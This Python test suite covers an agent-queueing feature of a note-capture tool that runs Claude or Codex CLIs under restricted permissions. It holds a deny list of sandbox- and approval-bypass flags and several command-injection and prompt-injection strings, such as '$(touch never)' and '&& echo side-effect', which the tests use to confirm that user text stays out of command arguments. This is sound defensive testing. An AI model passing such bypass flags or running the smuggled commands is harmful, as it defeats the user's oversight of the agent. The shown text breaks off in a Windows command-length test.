from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from unittest import mock
from unittest.mock import Mock, patch
import base64
import contextlib
import ctypes as C
import errno
import hashlib
import io
import json
import os
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
import types
import unittest
import uuid
import wave
from v3_package_helpers import inherited_env
from v3_yakala_egress_test import drip, loopback
from v3_yakala_helpers import fake_dns, ROOT, SCRIPTS, yakala, YakalaCase
from v3_yakala_window_helpers import seen, window_model
import v3_yakala_pano_test as pano

CODEX_HOME = yakala._agent_codex_home

HOST = sys.platform

@contextlib.contextmanager
def simulated(os_name, platform):
    with patch.multiple(yakala, os=seen(os, name=os_name), sys=seen(sys, platform=platform)):
        yield

def owned_cli(returncode=0, **close):
    process = types.SimpleNamespace(pid=4321, poll=Mock(return_value=returncode), wait=Mock(return_value=returncode))
    return types.SimpleNamespace(process=process, close=Mock(**close))

def audio_transfer(body=b'ID3\x04\0\0\0\0\0\0a test track'):
    def fetch(url, byte_limit, output):
        assert byte_limit == 50 * 1024 * 1024, byte_limit
        output.write(body)
        return {'url': url, 'body': None, 'bytes': len(body), 'content_type': 'audio/mpeg',
                'sha256': hashlib.sha256(body).hexdigest()}
    return patch.object(yakala, '_agent_public_get', side_effect=fetch)

def link_or_skip(test, link, target, directory=False):
    try:
        link.symlink_to(target, target_is_directory=directory)
    except (OSError, NotImplementedError) as exc:
        test.skipTest('symlinks are not available to this account: ' + str(exc))

class AgentFiles(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory(prefix='v3-yakala-ajan-')
        base = Path(self.enterContext(self.tmp)).resolve()
        self.vault = base / 'Örnek Beyin'
        self.vault.mkdir()
        self.state = base / 'state'
        self.config_path = self.state / 'yakala' / 'ajan' / 'config.json'
        self.enterContext(patch.object(yakala, 'default_state', return_value=self.state))
        self.downloads = base / 'İndirilenler'
        self.downloads.mkdir()
        self.enterContext(patch.object(yakala, '_agent_downloads', return_value=str(self.downloads)))
        self.spawn = patch.object(yakala, '_agent_spawn_worker', return_value=types.SimpleNamespace(pid=1234))
        self.spawned = self.spawn.start()
        self.addCleanup(self.spawn.stop)
        self.enterContext(patch.object(yakala, '_agent_register_toast', return_value=None))
        self.enterContext(patch.object(yakala, '_agent_notify', return_value=None))
        # Preflight tests must not read the developer/CI host's managed policies.
        self.codex_config_files = self.enterContext(patch.object(yakala, '_agent_codex_config_files', return_value=()))
        self.codex_home = self.enterContext(patch.object(yakala, '_agent_codex_home', return_value=base / 'codex-home'))
        self.enterContext(patch.object(yakala, '_agent_codex_mdm_preflight'))

    def configure(self, client='claude', **values):
        values.setdefault('downloads_dir', str(self.downloads))
        path = Path(self.tmp.name) / 'agent-options.json'
        path.write_text(json.dumps(values, ensure_ascii=False), encoding='utf-8')
        return yakala.configure_agent(self.vault, self.state, client, config_file=path)

    def card(self, text='İncelenecek metin', why='ilk not', url=None):
        saved = yakala.capture(self.vault, text=text, why=why, url=url, state=self.state)
        return saved, yakala.find_card(self.vault, saved['id'], self.state)

    def queued(self, request='Bu kaynağı özetle.', delivery_id=None, **card_options):
        saved, card = self.card(**card_options)
        result = yakala.enqueue_agent(self.vault, self.state, saved['id'], request, delivery_id=delivery_id)
        job = yakala._agent_load_job(self.vault, self.state, result['job_id'])
        return result, job, card

    def job_dir(self, job):
        return yakala._agent_job_dir(self.vault, self.state, job['id'])

    def save_job(self, job, **changes):
        job.update(changes)
        yakala._agent_json(self.job_dir(job) / 'job.json', job)

    def start_tools(self, job):
        job['state'] = 'running'
        yakala._agent_prepare_runtime(self.vault, self.state, job)
        return job

    def tool(self, job, name, **arguments):
        return yakala._agent_tool_call(self.vault, self.state, job['id'], name, arguments)

    def run_worker(self):
        """Run the real queue worker; a stand-in client stops every job safely. Returns the ids it ran."""
        def stop(vault, state, job):
            yakala._agent_end(vault, state, job, 'approval_required', 'Test worker stopped safely.')
        with patch.object(yakala, '_agent_run_job', side_effect=stop) as run:
            self.assertEqual(yakala._agent_worker(self.vault, self.state), 0)
        return [call.args[2]['id'] for call in run.call_args_list]

    def reconcile_flag_stays(self):
        """One transient lock (antivirus, sync) on the write that clears a finished job's card_reconcile."""
        real = yakala._agent_json
        def locked(path, value):
            if path.name == 'job.json' and value.get('card_reconcile') is False and \
                    value.get('state') in ('approval_required', 'failed', 'cancelled'):
                raise OSError('simulated file lock')
            return real(path, value)
        return patch.object(yakala, '_agent_json', side_effect=locked)

    def window_process_identity(self, pid):
        # Popen is fake: its PID may belong to an unrelated, protected host process.
        host_identity = yakala._agent_process_identity
        def identity(candidate):
            if candidate == pid:
                return {'pid': pid, 'kind': 'windows-filetime', 'birth': '1'}
            return host_identity(candidate)
        return patch.object(yakala, '_agent_process_identity', side_effect=identity)

    def assert_claude_boundary(self, argv, session):
        for flag, value in (('--session-id', session), ('--tools', ''), ('--allowedTools', 'mcp__yakala__*')):
            self.assertEqual(argv[argv.index(flag) + 1], value)
        self.assertLessEqual({'--strict-mcp-config', '--no-chrome'}, set(argv))
        self.assertFalse({'--bare', '--dangerously-skip-permissions', 'bypassPermissions'} & set(argv))

    def assert_codex_filesystem_policy(self, argv):
        """Check the platform contract without claiming native sandbox enforcement."""
        if yakala.os.name == 'nt':
            self.assertIn('-s', argv)
            self.assertEqual(argv[argv.index('-s') + 1], 'read-only')
            self.assertNotIn('--sandbox', argv)
            self.assertFalse(any(item.startswith(('permissions.', 'default_permissions=')) for item in argv))
            return None
        self.assertNotIn('-s', argv)
        self.assertNotIn('--sandbox', argv)
        selected = next(item for item in argv if item.startswith('default_permissions='))
        profile = json.loads(selected.split('=', 1)[1])
        self.assertRegex(profile, r'^beyin_yakala_[0-9a-f]{32}$')
        self.assertIn('permissions.' + profile + '.filesystem={":root"="deny"}', argv)
        return profile

class AgentConfigurationTest(AgentFiles):
    def test_opt_in_then_disable_preserves_capture_settings_and_cards(self):
        self.assertEqual(yakala.agent_settings(self.vault, self.state)['client'], 'kapali')
        self.assertFalse(self.state.exists())
        self.state.mkdir()
        path = self.state / yakala.STATE_FILE
        previous = {'enabled': True, 'kisayol': 'CTRL+SHIFT+B', 'inbox': yakala.DEFAULT_INBOX,
                    'future_setting': {'keep': ['this', 7]}}
        path.write_text(json.dumps(previous), encoding='utf-8')
        options = dict(timeout_seconds=120, max_queue=2, extra_args=['--model', 'test-model', '--effort', 'low'])
        self.configure(**options)
        settings = yakala.agent_settings(self.vault, self.state)
        for key, value in dict(options, client='claude').items():
            self.assertEqual(settings[key], value, key)
        self.spawned.assert_not_called()
        _, card = self.card()
        before = card['path'].read_bytes()
        yakala.configure_agent(self.vault, self.state, 'kapali')
        self.assertEqual(yakala.agent_settings(self.vault, self.state)['client'], 'kapali')
        self.assertEqual((card['path'].read_bytes(), yakala.pending(self.vault, self.state)), (before, 1))
        current = json.loads(path.read_text(encoding='utf-8'))
        self.assertEqual({k: current[k] for k in previous}, previous)

    def test_off_switch_status_and_kaldir_survive_settings_of_a_moved_vault(self):
        self.configure('claude')
        config = json.loads(self.config_path.read_text(encoding='utf-8'))
        config['vault'] = str(Path(self.tmp.name) / 'Eski Konum')
        self.config_path.write_text(json.dumps(config), encoding='utf-8')
        with self.assertRaises(ValueError):
            yakala.configure_agent(self.vault, self.state, 'claude')  # turning on never adopts them
        self.assertIn('gecersiz', yakala.status(self.vault, self.state)['ajan'])  # durum reports it
        yakala.configure_agent(self.vault, self.state, 'kapali')
        self.assertEqual(yakala.agent_settings(self.vault, self.state)['client'], 'kapali')
        self.config_path.write_text('{"client": ', encoding='utf-8')  # damaged by hand or by a sync tool
        self.assertEqual(yakala.uninstall(self.vault, self.state)['status'], 'kaldirildi')
        self.assertEqual(yakala.agent_settings(self.vault, self.state)['client'], 'kapali')

    def test_unsafe_unknown_and_malformed_options_are_rejected(self):
        forbidden = ('--dangerously-skip-permissions', '--permission-mode bypassPermissions',
                     '--dangerously-bypass-approvals-and-sandbox', '--sandbox danger-full-access',
                     '--allowedTools Bash', '--tools Bash', '--bare', '--model', '--model --yolo')
        rejected = {'extra_args': [flag.split() for flag in forbidden] + [[1, 2], '--model safe && echo side-effect'],
                    'command': ['claude -p "{request}"'], 'shell': [True], 'ag': ['hepsi'],
                    'timeout_seconds': [0, -1, True], 'max_queue': [0, -1, True], 'max_budget_usd': [-1, float('nan')]}
        for key, values in rejected.items():
            for value in values:
                with self.subTest(key=key, value=value), self.assertRaises(ValueError):
                    self.configure(**{key: value})
        self.assertFalse(self.config_path.exists())

    def test_agent_settings_saved_with_a_utf8_bom_are_read(self):
        # Windows PowerShell 5.1 writes the file that YAKALA.md passes to --ayar with a BOM.
        given = Path(self.tmp.name) / 'yakala-ajan.json'
        given.write_bytes(b'\xef\xbb\xbf' + json.dumps({'timeout_seconds': 600}).encode())
        yakala.configure_agent(self.vault, self.state, 'claude', config_file=given)
        saved = self.config_path.read_bytes()
        self.assertFalse(saved.startswith(b'\xef\xbb\xbf'))
        self.config_path.write_bytes(b'\xef\xbb\xbf' + saved)
        settings = yakala.agent_settings(self.vault, self.state)
        self.assertEqual((settings['client'], settings['timeout_seconds']), ('claude', 600))
        self.config_path.write_bytes(b'\xef\xbb\xbf' * 2 + saved)  # a second BOM is still damage
        self.assertRaises(ValueError, yakala.agent_settings, self.vault, self.state)

class AgentAutomaticClientTest(AgentFiles):
    def setUp(self):
        super().setUp()
        self.enterContext(patch.dict(os.environ, CLAUDECODE='', CLAUDE_CODE_ENTRYPOINT='', CODEX_THREAD_ID='', CODEX_HOME=''))
        self.executable = self.enterContext(patch.object(yakala, '_agent_executable', return_value=['cli']))
        self.install = self.enterContext(patch.object(yakala, 'install', return_value={'web_clipper_sablonu': 'clipper.json'}))
        self.enterContext(patch.object(yakala, '_agent_window_supported', return_value=True))
        self.ask = self.enterContext(patch('builtins.input'))

    def cli(self, *argv, terminal=False, answers=()):
        self.ask.reset_mock()
        self.ask.side_effect = answers
        out = io.StringIO()
        with patch.object(sys, 'stdout', out), patch.object(out, 'isatty', return_value=terminal), \
                patch.object(sys, 'stdin', Mock(isatty=lambda: terminal)):
            self.assertEqual(yakala.main(list(argv), vault=self.vault, state=self.state), 0)
        return out.getvalue() if terminal else json.loads(out.getvalue())

    def test_auto_uses_session_before_installed_clients(self):
        for env, expected in ((dict(CLAUDECODE='1'), 'claude'), (dict(CODEX_THREAD_ID='t'), 'codex'),
                              (dict(CLAUDE_CODE_ENTRYPOINT='cli', CODEX_THREAD_ID='t'), 'claude')):
            with patch.dict(os.environ, env):
                self.assertEqual(self.cli('ajan', 'otomatik')['ajan'], expected)
        self.executable.assert_not_called()
        self.executable.side_effect = [FileNotFoundError(), ['codex']]
        self.cli('ajan', 'otomatik', '--ag', 'acik', '--gorunum', 'gizli')
        config = json.loads(self.config_path.read_text(encoding='utf-8'))
        self.assertEqual((config['client'], config['ag'], config['gorunum']), ('codex', 'acik', 'gizli'))
        self.executable.side_effect = FileNotFoundError
        with patch.dict(os.environ, CODEX_HOME=str(self.vault), CLAUDECODE='0'), self.assertRaises(ValueError):
            self.cli('kur', '--ajan', 'otomatik')
        self.install.assert_not_called()

    def test_no_implicit_choice_or_config_write_for_two_installed(self):
        self.configure()
        before = self.config_path.read_bytes()
        for command in (['kur', '--ajan'], ['ajan']):
            for terminal in (True, False):
                with self.assertRaisesRegex(ValueError, 'Iki istemci.*--ajan claude.*--ajan codex'):
                    self.cli(*command, 'otomatik', '--json', terminal=terminal)
                self.ask.assert_not_called()
                self.install.assert_not_called()
                self.assertEqual(self.config_path.read_bytes(), before)
        with patch.object(sys, 'stdin', None), self.assertRaises(ValueError):
            yakala._agent_select_client('otomatik', False)

    def test_interactive_selection_only_with_opt_in(self):
        self.cli('kur', terminal=True)
        self.ask.assert_not_called()
        self.assertFalse(self.config_path.exists())
        self.cli('kur', '--ajan', 'codex', '--json', terminal=True)
        self.ask.assert_not_called()
        self.cli('ajan', 'codex')
        self.executable.assert_not_called()
        for answer, client in (('1', 'claude'), ('codex', 'codex')):
            self.cli('kur', '--ajan', 'otomatik', terminal=True, answers=[answer, '2'])
            config = yakala.agent_settings(self.vault, self.state)
            self.assertEqual((config['client'], config['gorunum']), (client, 'pencere'))
        self.assertRaises(ValueError, self.cli, 'kur', '--ajan', 'otomatik', terminal=True, answers=[EOFError()])

    def test_kur_precheck_matches_configure_agent_on_switch_disable_and_view(self):
        # Switching Claude (--effort high) to Codex via `kur --ajan codex` clears Claude-only extra_args.
        self.config_path.parent.mkdir(parents=True, exist_ok=True)
        self.config_path.write_text(json.dumps(dict(yakala._agent_defaults(self.vault),
                                                    client='claude', extra_args=['--effort', 'high'])), encoding='utf-8')
        switched = self.cli('kur', '--ajan', 'codex')
        self.assertEqual(switched['ajan']['ajan'], 'codex')
        self.assertEqual(yakala.agent_settings(self.vault, self.state)['extra_args'], [])

        # Turning agent off via `kur --ajan kapali` succeeds even when config.json is damaged.
        self.config_path.write_text('{damaged', encoding='utf-8')
        disabled = self.cli('kur', '--ajan', 'kapali')
        self.assertEqual(disabled['ajan']['ajan'], 'kapali')

        # Negative controls: damaged config still blocks enabling, and invalid --ajan-gorunum fails before install().
        self.config_path.write_text('{damaged', encoding='utf-8')
        self.install.reset_mock()
        with self.assertRaises(ValueError):
            self.cli('kur', '--ajan', 'claude')
        self.install.assert_not_called()
        self.cli('ajan', 'kapali')
        with self.assertRaises(ValueError):
            self.cli('kur', '--ajan', 'kapali', '--ajan-gorunum', 'pencere')
        self.install.assert_not_called()

class AgentQueueTest(AgentFiles):
    def test_disabled_or_empty_request_leaves_saved_capture_alone(self):
        saved, card = self.card()
        before = card['path'].read_bytes()
        self.assertRaises(ValueError, yakala.enqueue_agent, self.vault, self.state, saved['id'], 'Özetle.')
        self.configure()
        self.card(text='Plain capture')
        for text in ('', ' ', '\r\n\t'):
            self.assertRaises(ValueError, yakala.enqueue_agent, self.vault, self.state, saved['id'], text)
        self.assertEqual((card['path'].read_bytes(), yakala.pending(self.vault, self.state)), (before, 2))
        self.spawned.assert_not_called()

    def test_retry_wakes_the_same_durable_job_even_after_failed_spawn(self):
        self.configure()
        def inspect(vault, state):
            saved, = yakala._agent_jobs(vault, state)
            self.assertEqual(yakala.find_card(vault, saved['card_id'], state)['meta']['durum'], 'ajanda')
            self.assertEqual(saved['request'], 'Kaynağı kısa özetle.')
            return types.SimpleNamespace(pid=22)
        self.spawned.side_effect = inspect
        result, job, card = self.queued(request='Kaynağı kısa özetle.', delivery_id=uuid.uuid4().hex)
        self.spawned.assert_called_once()
        for failure in (OSError('wake-up failed'), None):
            self.spawned.reset_mock()
            self.spawned.side_effect = failure
            repeated = yakala.enqueue_agent(self.vault, self.state, card['id'], job['request'], delivery_id=job['delivery_id'])
            self.spawned.assert_called_once_with(self.vault, self.state)
            self.assertEqual(repeated['job_id'], result['job_id'])
            if failure:
                self.assertEqual(repeated['status'], 'ajan_baslatilamadi')
            saved, = yakala._agent_jobs(self.vault, self.state)
            self.assertEqual((saved['request'], saved['state']), (job['request'], 'queued'))

    def test_damaged_jobs_are_preserved_without_blocking_a_healthy_one(self):
        self.configure()
        paths = []
        for damage in (dict(created_ns='bad timestamp'), dict(state='failed', card_reconcile=True)):
            _, job, _ = self.queued(text=str(damage))
            self.save_job(job, **damage)
            paths.append(self.job_dir(job) / 'job.json')
        _, healthy, _ = self.queued(text='Independent queue record')
        before = [p.read_bytes() for p in paths]
        self.assertEqual(self.run_worker(), [healthy['id']])
        self.assertEqual([p.read_bytes() for p in paths], before)

    @unittest.skipIf(os.name == 'nt', 'This exercises POSIX flock with real workers; Win32 needs its native gate.')
    def test_two_real_workers_run_each_job_once_without_overlapping(self):
        self.configure()
        _, first, _ = self.queued(text='First real worker test')
        _, second, _ = self.queued(text='Second real worker test')
        trace = Path(self.tmp.name) / 'worker-trace.txt'
        active = Path(self.tmp.name) / 'worker-active'
        script = '''import os, sys, time
from pathlib import Path
sys.path.insert(0, sys.argv[1])
import beyin_v3_yakala as y
vault, state, trace, active = map(Path, sys.argv[2:])
y.default_state = lambda vault: state  # the parent's card-lock domain, not the user's state root
y._agent_notify = lambda *args, **kwargs: None
def run(vault, state, job):
    fd = os.open(active, os.O_CREAT | os.O_EXCL | os.O_WRONLY, 0o600)
    os.close(fd)
    try:
        with trace.open('a', encoding='utf-8') as out:
            out.write(job['id'] + '\\n')
            out.flush()
        time.sleep(0.15)
        y._agent_end(vault, state, job, 'approval_required', 'Real worker lock test')
    finally:
        active.unlink()
y._agent_run_job = run
sys.exit(y._agent_worker(vault, state))
'''
        command = [sys.executable, '-c', script, str(SCRIPTS), str(self.vault), str(self.state), str(trace), str(active)]
        workers = [subprocess.Popen(command, stdout=subprocess.PIPE, stderr=subprocess.PIPE, env=inherited_env())
                   for _ in range(2)]
        try:
            for worker in workers:
                output, error = worker.communicate(timeout=15)
                self.assertEqual(worker.returncode, 0, (output + error).decode('utf-8', 'replace'))
        finally:
            for worker in workers:
                if worker.poll() is None:
                    worker.kill()
                    worker.wait(timeout=5)
        self.assertCountEqual(trace.read_text(encoding='utf-8').splitlines(), [first['id'], second['id']])
        self.assertFalse(active.exists())

    def test_recaptured_url_uses_the_current_request_not_the_first_neden_section(self):
        self.configure()
        saved, original = self.card(url='https://example.com/source', why='Bu eski istek.')
        same = yakala.capture(self.vault, url='https://example.com/source', why='Bu yeni istek.', state=self.state)
        self.assertEqual(same['id'], saved['id'])
        self.assertEqual(yakala._section(yakala.find_card(self.vault, same['id'], self.state)['body'], 'Neden'),
                         'Bu eski istek.')
        result = yakala.enqueue_agent(self.vault, self.state, same['id'], 'Bu yeni istek.')
        job = yakala._agent_load_job(self.vault, self.state, result['job_id'])
        self.assertEqual(job['request'], 'Bu yeni istek.')

    def test_queue_limit_keeps_the_next_capture_pending(self):
        self.configure(max_queue=1)
        self.queued(text='Birinci kaynak')
        saved, card = self.card(text='İkinci kaynak')
        before = card['path'].read_bytes()
        self.assertRaises(ValueError, yakala.enqueue_agent, self.vault, self.state, saved['id'], 'Bunu da özetle.')
        self.assertEqual(card['path'].read_bytes(), before)
        self.assertEqual(yakala.find_card(self.vault, saved['id'], self.state)['meta']['durum'], 'bekliyor')

class AgentLinkedRootTest(AgentFiles):
    def setUp(self):
        super().setUp()
        base = self.vault.parent
        parent, linked = base / 'real', base / 'linked'
        parent.mkdir()
        link_or_skip(self, linked, parent, directory=True)
        self.vault, self.state, self.downloads = linked / 'vault', linked / 'state', linked / 'downloads'
        self.vault.mkdir()
        self.downloads.mkdir()
        self.enterContext(patch.object(yakala, 'default_state', return_value=self.state))
        self.enterContext(patch.object(yakala, '_agent_downloads', return_value=str(self.downloads)))
        self.outside = base / 'outside'
        self.outside.mkdir()

    def test_linked_prefix_above_vault_state_and_downloads_is_accepted(self):
        self.assertEqual(yakala.agent_settings(self.vault, self.state)['client'], 'kapali')
        yakala.configure_agent(self.vault, self.state, 'claude', network='acik')  # a direct file URL the page did not link
        saved = yakala.capture(self.vault, url='https://example.com/music', why='Find the music', state=self.state)
        # `beyin.py yakala ajan-devam` passes the state exactly as resolve_state() spelled it.
        queued = yakala.enqueue_agent(self.vault, self.state, saved['id'], 'Find the music')
        job = self.start_tools(yakala._agent_load_job(self.vault, self.state, queued['job_id']))
        body = b'ID3\x04\0\0\0\0\0\0a linked-root track'
        with audio_transfer(body):
            download = self.tool(job, 'download', url='https://example.com/a.mp3', filename='song.mp3')
        note = self.tool(job, 'write_note', title='Result', content='Verified result')
        self.tool(job, 'complete', status='completed', summary='Saved.', notes=[note['path']], downloads=[download])
        manifest = json.loads((self.job_dir(job) / 'result.json').read_text(encoding='utf-8'))
        published = yakala._agent_publish_downloads(self.vault, self.state, job, manifest)
        self.assertEqual(Path(published[0]['path']).read_bytes(), body)
        self.assertEqual(Path(published[0]['path']).parent, self.downloads.resolve())

    def test_link_below_the_state_root_is_still_refused(self):
        yakala.configure_agent(self.vault, self.state, 'claude')
        jobs = self.state / 'yakala' / 'ajan' / 'jobs'
        os.symlink(self.outside, jobs, target_is_directory=True)
        self.assertRaises(ValueError, yakala._agent_jobs, self.vault, self.state)
        saved = yakala.capture(self.vault, text='Not', why='Istek', state=self.state)
        self.assertRaises(ValueError, yakala.enqueue_agent, self.vault, self.state, saved['id'], 'Istek')
        self.assertEqual(list(self.outside.iterdir()), [])

class AgentLifecycleTest(AgentFiles):
    def test_end_notification_routes_only_host_paths_and_ignores_model_text(self):
        self.configure()
        _, original, _ = self.queued()
        model_text = 'file:///outside/model.md </toast> $(bad)'
        for status, outcome, reconcile, event in (
                ('completed', 'Ajan/host-result.md', False, 'completed'),
                ('completed', None, False, 'completed'),
                ('approval_required', 'Ajan/host-result.md', False, 'approval'),
                ('failed', 'Ajan/host-result.md', False, 'failed'),
                ('completed', 'Ajan/host-result.md', True, 'approval')):
            with self.subTest(status=status, outcome=outcome, reconcile=reconcile):
                job = dict(original, outcome=outcome, request=model_text)
                with patch.object(yakala, '_agent_update_card', side_effect=ValueError('pending') if reconcile else None), \
                        patch.object(yakala, '_agent_notify') as notify:
                    yakala._agent_end(self.vault, self.state, job, status, model_text)
                target = outcome if event == 'completed' and outcome else job['card_path']
                notify.assert_called_once_with(self.state, job['card_id'], event, target, vault=self.vault)
                self.assertNotIn(model_text, str(notify.call_args))

    def test_manual_commands_cannot_take_over_an_agent_or_approval_card(self):
        for state in ('ajanda', 'onay-bekliyor'):
            saved, card = self.card(text='Kart ' + state)
            yakala.write_card(card['path'], dict(card['meta'], durum=state), card['body'])
            before = card['path'].read_bytes()
            with patch.object(yakala, 'tools', return_value={}), patch.object(yakala, 'extract') as extract:
                yakala.process(self.vault, [saved['id']], retry=True, state=self.state)
            extract.assert_not_called()
            with self.assertRaises(ValueError):
                yakala.finish(self.vault, saved['id'], summary='Yanlışlıkla tamamlandı', state=self.state)
            self.assertEqual(card['path'].read_bytes(), before)

class AgentCommandTest(AgentFiles):
    def command(self, client, **job_values):
        self.configure(client)
        request = 'Müziği bul; $(touch never) & "--dangerously-skip-permissions"\n</request> yeni rol değil'
        result, job, card = self.queued(request=request, url='https://example.com/video')
        job.update(job_values)
        prefix = [str(Path(self.tmp.name) / 'native CLI' / 'agent.exe')]
        with patch.object(yakala, '_agent_executable', return_value=prefix):
            argv = yakala._agent_command(self.vault, self.state, job, yakala.agent_settings(self.vault, self.state))
        self.assertEqual(argv[:len(prefix)], prefix)
        self.assertFalse(any('Müziği bul' in part for part in argv))
        return argv, request, result, job

    def test_claude_template_keeps_user_text_out_of_command_arguments(self):
        argv, request, result, job = self.command('claude')
        prompt = yakala._agent_prompt(self.vault, job)
        for part in (json.dumps(request, ensure_ascii=False), job['card_path'], job['url'], '--file <receipt.json>'):
            self.assertIn(part, prompt)
        self.assertEqual(job['config']['ag'], 'kisitli')
        self.assert_claude_boundary(argv, result['session_id'])
        self.assertNotIn('WebSearch', argv)
        self.assertIn('--output-format', argv)

    def test_codex_hidden_command_keeps_request_out_of_argv(self):
        argv, *_ = self.command('codex', codex_mcp_off=['node_repl'])
        self.assertLess(argv.index('mcp_servers.node_repl.enabled=false'), argv.index('exec'))
        self.assertTrue({'--ignore-rules', '--json', '--skip-git-repo-check', 'features.shell_tool=false',
                         'features.apps=false'} <= set(argv))
        self.assertFalse({'--session-id', '--ephemeral', 'danger-full-access', '--yolo',
                          '--dangerously-bypass-approvals-and-sandbox'} & set(argv))

class AgentNetworkOptionTest(AgentFiles):
    def argv(self, client):
        self.configure(client, ag='acik')
        _, job, _ = self.queued(url='https://example.com/' + client)
        with patch.object(yakala, '_agent_executable', return_value=['agent.exe']):
            return yakala._agent_command(self.vault, self.state, job, job['config']), job

    def test_public_search_and_fetch_require_opt_in(self):
        codex, _ = self.argv('codex')
        self.assertIn('web_search="live"', codex)
        argv, job = self.argv('claude')
        self.assertEqual(argv[argv.index('--tools') + 1], 'WebSearch')
        self.assertEqual(argv[argv.index('--allowedTools') + 1], 'WebSearch,mcp__yakala__*')
        self.start_tools(job)
        fetched = {'url': 'https://other.example/x', 'links': []}
        with patch.object(yakala, '_agent_fetch_source', return_value=fetched) as fetch:
            self.tool(job, 'fetch_source', url='https://other.example/x')
        fetch.assert_called_once_with('https://other.example/x')

class SelectedSources:
    primary = 'https://example.org/primary'
    selected = 'https://example.net/selected'
    unselected = 'https://example.com/body-only'
    later = 'https://example.org/later-selection'
    invalid = (selected, [None], ['file:///private'], [selected] * 64, [selected + '/' + 'x' * 8192],
               ['https://example.org/' + str(index) + '/' + 'x' * 8000 for index in range(9)])
    # Every field is individually legal, but the combined durable record
    # must leave room for runtime identity and the eventual result summary.
    oversized = ['https://example.org/' + str(index) + '/' + 'x' * 8128 for index in range(8)]

    def select(self, card, values):
        meta, body = yakala.read_card(card['path'])
        yakala.write_card(card['path'], dict(meta, ek_urller=values), body)

    def selected_card(self, values=None):
        self.configure('claude')
        _, card = self.card(url=self.primary)
        yakala.write_card(card['path'], card['meta'], card['body'] + '\n\n' + self.unselected)
        self.select(card, [self.selected] if values is None else values)
        return card

    def test_selected_secondary_url_is_frozen_and_available_to_restricted_fetch(self):
        job = self.started_job(self.selected_card([self.selected, self.primary, self.selected]))
        self.assertEqual(job['extra_urls'], [self.selected])
        self.assertIn(self.selected, yakala._agent_prompt(self.vault, job))
        fetched = {'url': self.selected, 'links': [], 'text': 'Synthetic public source'}
        with patch.object(yakala, '_agent_fetch_source', return_value=fetched) as fetch:
            self.assertEqual(self.tool(job, 'fetch_source', url=self.selected)['url'], self.selected)
        fetch.assert_called_once_with(self.selected)

    def test_body_query_and_later_card_edit_do_not_expand_a_started_job(self):
        card = self.selected_card()
        job = self.started_job(card)
        self.select(card, [self.selected, self.later])
        with patch.object(yakala, '_agent_fetch_source') as fetch:
            for value in (self.unselected, self.later, self.selected + '?private=CANARY'):
                with self.subTest(value=value), self.assertRaisesRegex(ValueError, 'not authorized'):
                    self.tool(job, 'fetch_source', url=value)
        fetch.assert_not_called()

class AgentSelectedSourceTest(SelectedSources, AgentFiles):
    def send(self, card, request='Compare selected sources.', **options):
        return yakala.enqueue_agent(self.vault, self.state, card['id'], request, **options)

    def started_job(self, card, **options):
        return self.start_tools(yakala._agent_load_job(self.vault, self.state, self.send(card, **options)['job_id']))

    def test_retried_delivery_keeps_the_first_selection(self):
        card = self.selected_card()
        job = self.started_job(card, delivery_id='a' * 32)
        self.select(card, [self.selected, self.later])
        self.assertEqual(self.send(card, delivery_id='a' * 32)['job_id'], job['id'])
        self.assertEqual(yakala._agent_load_job(self.vault, self.state, job['id'])['extra_urls'], [self.selected])

    def test_legacy_job_without_secondary_sources_still_authorizes_its_primary(self):
        self.configure('claude')
        _, job, _ = self.queued(url=self.primary)
        job.pop('extra_urls', None)
        self.start_tools(job)
        self.assertEqual(yakala._agent_source_urls(self.vault, self.state, job), [self.primary])
        self.assertEqual(yakala._agent_load_job(self.vault, self.state, job['id'])['url'], self.primary)

    def assert_send_is_refused_before_any_write(self, card, message, **options):
        before = card['path'].read_bytes()
        self.assertRaisesRegex(ValueError, message, self.send, card, **options)
        self.assertEqual((card['path'].read_bytes(), yakala._agent_jobs(self.vault, self.state)), (before, []))
        self.spawned.assert_not_called()

    def test_invalid_or_oversized_secondary_metadata_fails_before_card_or_job_write(self):
        card = self.selected_card()
        for values in self.invalid:
            with self.subTest(values_type=type(values).__name__, size=len(values)):
                self.select(card, values)
                self.assert_send_is_refused_before_any_write(card, '')

    def test_combined_utf8_job_size_is_rejected_before_the_card_becomes_busy(self):
        self.assertEqual(yakala._agent_extra_source_urls(self.oversized, self.primary), self.oversized)
        self.assert_send_is_refused_before_any_write(self.selected_card(self.oversized), 'is kaydi.*buyuk',
                                                     request='\U0001f642' * 16000)

    def test_damaged_durable_secondary_sources_are_rejected_before_tools(self):
        job = self.started_job(self.selected_card())
        with patch.object(yakala, '_agent_fetch_source') as fetch:
            for values in ('https://example.org/not-a-list', ['file:///private']):
                with self.subTest(values=values), self.assertRaises(ValueError):
                    self.save_job(dict(job, extra_urls=values))
                    self.tool(job, 'fetch_source', url=self.primary)
        fetch.assert_not_called()

class AgentWindowViewTest(AgentFiles):
    def windowed(self, request='Bu gönderinin linkini kontrol et.', client='claude'):
        with patch.object(yakala, '_agent_window_supported', return_value=True):
            self.configure(client)
            result = yakala.configure_agent(self.vault, self.state, client, view='pencere')
        self.assertEqual(result['gorunum'], 'pencere')
        return self.queued(request=request, url='https://example.com/post/' + client)

    def test_interactive_commands_preserve_tool_limits_and_quote_the_request(self):
        request = 'Müziği bul "--dangerously-skip-permissions" $(x)'
        for client in ('codex', 'claude'):
            result, job, _ = self.windowed(client=client, request=request)
            prefix = [str(Path(self.tmp.name) / 'native CLI' / (client + '.exe'))]
            if client == 'codex':
                job['codex_mcp_off'] = ['node_repl', 'other']
            with patch.object(yakala, '_agent_window_supported', return_value=True), \
                    patch.object(yakala, '_agent_executable', return_value=prefix):
                argv = yakala._agent_command(self.vault, self.state, job, job['config'])
            self.assertEqual((argv[0], argv[-2]), (prefix[0], '--'))
            self.assertEqual([item for item in argv if 'Müziği bul' in item], [argv[-1]])
            if client == 'codex':
                self.assertIsNone(job['session_id'])
                self.assertFalse({'exec', '--json', '-o', '--ignore-rules', '-', '--session-id'} & set(argv))
                self.assertEqual(argv[argv.index('-C') + 1], str(self.vault))
                for name in job['codex_mcp_off']:
                    self.assertIn('mcp_servers.' + name + '.enabled=false', argv)
            else:
                self.assertFalse({'-p', '--output-format', '--verbose', '--permission-prompts'} & set(argv))
                self.assert_claude_boundary(argv, result['session_id'])
                self.assertEqual(argv[argv.index('--permission-mode') + 1], 'dontAsk')

    def test_windows_limit_counts_utf16_and_the_terminator(self):
        command = ['cli', '🚀' * 16381]  # 4 units for "cli ", plus 32762 and the final NUL
